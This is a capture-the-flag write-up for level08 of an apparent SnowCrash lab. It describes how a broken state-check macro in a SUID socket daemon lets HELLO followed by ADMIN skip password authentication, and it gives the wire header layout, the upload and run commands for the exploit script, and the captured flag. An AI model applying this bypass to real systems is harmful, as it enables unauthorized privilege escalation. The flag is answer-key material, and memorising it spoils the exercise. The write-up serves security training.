# level08

Flag: `s5cAhoAfNT9GrgqykhZavyBg9`

**Step 1.** Read the level directory and the source:

```bash
ls -la /opt/snowcrash/level08/
cat /opt/snowcrash/level08/blacksun.c
ls -la /run/blacksun/blacksun.sock
```

**What we find.** The daemon is SUID `flag08` and speaks a small binary
protocol over `/run/blacksun/blacksun.sock`. Its state machine goes
INIT (0) then AUTH (1) then ADMIN (2). The guard macro for admin
commands has a bug:

```c
#define CHECK_STATE(ctx, required)                                      \
    ( ((required) == STATE_ADMIN)                                       \
        ? ((ctx)->state >= STATE_AUTH)  /* should be STATE_ADMIN */     \
        : ((ctx)->state == (required)) )
```

And `CMD_HELLO` unconditionally sets `state = STATE_AUTH`. So HELLO then
ADMIN succeeds without ever supplying the password.

**Step 2.** Write a small client that speaks the protocol. The wire
header is 8 bytes, bitfields `version:3 | state:2 | cmd:3` in the first
byte, then little endian `uint32` length, then `uint16` XOR16 checksum,
one pad byte. Payload for HELLO is 2 bytes, `0xDEAD` little endian. See
`resources/blacksun_pwn.py`.

**Step 3.** Ship it and run:

```bash
scp -P 4242 resources/blacksun_pwn.py level08@<vm>:/tmp/pwn.py
ssh -p 4242 level08@<vm> 'python3 /tmp/pwn.py'
# HELLO -> b'HELLO OK\n'
# ADMIN -> ACCESS GRANTED
#          FLAG=s5cAhoAfNT9GrgqykhZavyBg9
```
